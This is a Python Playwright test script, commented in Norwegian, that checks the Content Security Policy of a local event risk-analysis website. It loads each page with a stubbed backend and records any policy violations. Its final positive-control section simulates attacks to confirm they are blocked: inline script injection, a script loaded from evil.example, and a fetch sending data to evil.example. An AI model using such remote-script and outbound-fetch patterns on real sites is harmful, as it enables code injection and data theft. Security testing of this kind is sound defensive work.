"""Tester innholdspolicyen (CSP): alle sider lastes med policyen på, og ingen brudd skal oppstå.
Positive kontroller: kode satt inn i siden og kall til ukjente nettsteder skal blokkeres."""
import asyncio, subprocess, time, json, re, sys
sys.path.insert(0, "/home/claude/scripts")
from playwright.async_api import async_playwright
import shots_ros

PORT = 8790
BASE = f"http://localhost:{PORT}/"
STUB = re.search(r'STUB = """(.*?)"""', open("/home/claude/scripts/shots.py").read(), re.S).group(1)
STUB = STUB.replace("eq(){return q},", "eq(){return q}, order(){return q}, limit(){return q}, gte(){return q},")
STUB = STUB.replace("maybeSingle: async () => ({ data: logged ? { full_name:", "maybeSingle: async () => ({ data: logged ? { role: 'admin', full_name:")
STUB_ROS = shots_ros.STUB

INIT = """
window.__csp = [];
document.addEventListener('securitypolicyviolation', (e) => window.__csp.push(e.violatedDirective + ' ' + (e.blockedURI || '') + ' ' + (e.sourceFile || '') + ':' + e.lineNumber));
"""

async def main():
    srv = subprocess.Popen(["python3", "-m", "http.server", str(PORT), "-d", "/home/claude/arros"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1)
    feil = []
    async with async_playwright() as p:
        b = await p.chromium.launch()

        async def side(url, stub=None, logged=False, etter=None, vent=900):
            ctx = await b.new_context(viewport={"width": 1280, "height": 1000}, accept_downloads=True)
            await ctx.add_init_script(INIT + f"localStorage.setItem('stub_logged','{1 if logged else 0}');")
            nadd = []
            async def route(r):
                u = r.request.url
                if stub and "supabase-js" in u: await r.fulfill(body=stub, content_type="application/javascript")
                elif "localhost" in u: await r.continue_()
                elif "supabase.co" in u:
                    nadd.append("supabase")
                    await r.fulfill(body="{}", status=200, content_type="application/json", headers={"access-control-allow-origin": "*", "access-control-allow-headers": "*"})
                elif "geonorge" in u or "photon" in u:
                    nadd.append(u.split("/")[2])
                    await r.fulfill(body='{"adresser":[],"navn":[],"features":[]}', content_type="application/json", headers={"access-control-allow-origin": "*"})
                else:
                    nadd.append("ANNET " + u); await r.fulfill(body="")
            await ctx.route("**/*", route)
            pg = await ctx.new_page()
            konsoll = []
            pg.on("console", lambda m: m.type == "error" and konsoll.append(m.text))
            pg.on("pageerror", lambda e: konsoll.append("JS: " + str(e)))
            await pg.goto(BASE + url); await pg.wait_for_timeout(vent)
            ekstra = await etter(pg) if etter else ""
            brudd = await pg.evaluate("window.__csp")
            skrift = await pg.evaluate("document.fonts.check('16px Manrope') && [...document.fonts].some(f => f.family.includes('Manrope') && f.status === 'loaded')")
            print(f"{url:24} brudd={brudd} nett={sorted(set(nadd))} manrope={skrift} {ekstra}")
            for k in konsoll: print("   konsoll:", k[:200])
            if brudd: feil.append((url, brudd))
            await ctx.close()

        # Uten innlogging, ekte supabase-js
        async def kall_supabase(pg):
            r = await pg.evaluate("fetch(ARROS_CONFIG.supabaseUrl + '/auth/v1/health').then(r => r.status).catch(e => 'feil ' + e)")
            lib = await pg.evaluate("typeof window.supabase?.createClient")
            return f"supabase-kall={r} lib={lib}"
        for u in ["index.html", "logg-inn.html", "personvern.html", "vilkar.html", "ros-analyse-arrangement.html", "sanitetsberegning-arrangement.html", "ros-analyse-konsert-festival.html", "ros-analyse-idrettsarrangement.html", "ros-analyse-lop-ritt-renn.html", "ros-analyse-byfest-marked-messe.html", "om-arros.html", "sanitetskalkulator.html", "eksempel-ros-analyse.html"]:
            await side(u, etter=kall_supabase if u in ("index.html", "logg-inn.html") else None)

        # Innlogget (stub)
        await side("panel.html", stub=STUB, logged=True)
        async def stedsok(pg):
            await pg.fill("#f-sted", "Stevneplassen Skien"); await pg.wait_for_timeout(1200)
            return ""
        await side("ny-ros.html", stub=STUB, logged=True, etter=stedsok)
        async def word(pg):
            ok = await pg.evaluate("""async () => {
              await new Promise((res, rej) => { const s = document.createElement('script'); s.src = 'js/vendor/docx-9.8.1.js'; s.onload = res; s.onerror = rej; document.head.appendChild(s); });
              const bl = await RosWord.lag(%s, '1.0', {}); return bl.size; }""" % json.dumps(shots_ros.ROW))
            rapport = await pg.evaluate("document.querySelectorAll('.rmatrix').length")
            return f"word-bytes={ok} matriser={rapport}"
        await side("ros.html?id=test", stub=STUB_ROS, logged=True, etter=word, vent=1500)
        async def excel(pg):
            await pg.evaluate("""() => new Promise((res, rej) => { const s = document.createElement('script'); s.src = 'js/vendor/xlsx-0.18.5.js'; s.onload = res; s.onerror = rej; document.head.appendChild(s); })""")
            async with pg.expect_download() as d:
                await pg.evaluate("""() => { const wb = XLSX.utils.book_new(); XLSX.utils.book_append_sheet(wb, XLSX.utils.aoa_to_sheet([["a", 1]]), "Ark"); XLSX.writeFile(wb, "test.xlsx"); }""")
            dl = await d.value
            return f"excel={dl.suggested_filename}"
        await side("admin.html", stub=STUB, logged=True, etter=excel, vent=1200)

        # Positive kontroller: skal blokkeres
        async def angrep(pg):
            await pg.evaluate("(() => { const s = document.createElement('script'); s.textContent = 'window.__inline = 1'; document.body.appendChild(s); })()")
            await pg.evaluate("(() => { const s = document.createElement('script'); s.src = 'https://evil.example/x.js'; document.body.appendChild(s); })()")
            r = await pg.evaluate("fetch('https://evil.example/data').then(() => 'sluppet gjennom').catch(() => 'blokkert')")
            await pg.wait_for_timeout(300)
            inline = await pg.evaluate("window.__inline")
            brudd = await pg.evaluate("window.__csp")
            return f"\n   KONTROLL: inline-kode kjørte={inline} fetch={r} brudd registrert={len(brudd)} {brudd}"
        ctx = await b.new_context(); await ctx.add_init_script(INIT); pg = await ctx.new_page()
        await pg.goto(BASE + "index.html"); await pg.wait_for_timeout(500); print(await angrep(pg))
        await b.close()
    srv.terminate()
    print("\nBRUDD PÅ VANLIGE SIDER:", feil or "ingen")

asyncio.run(main())
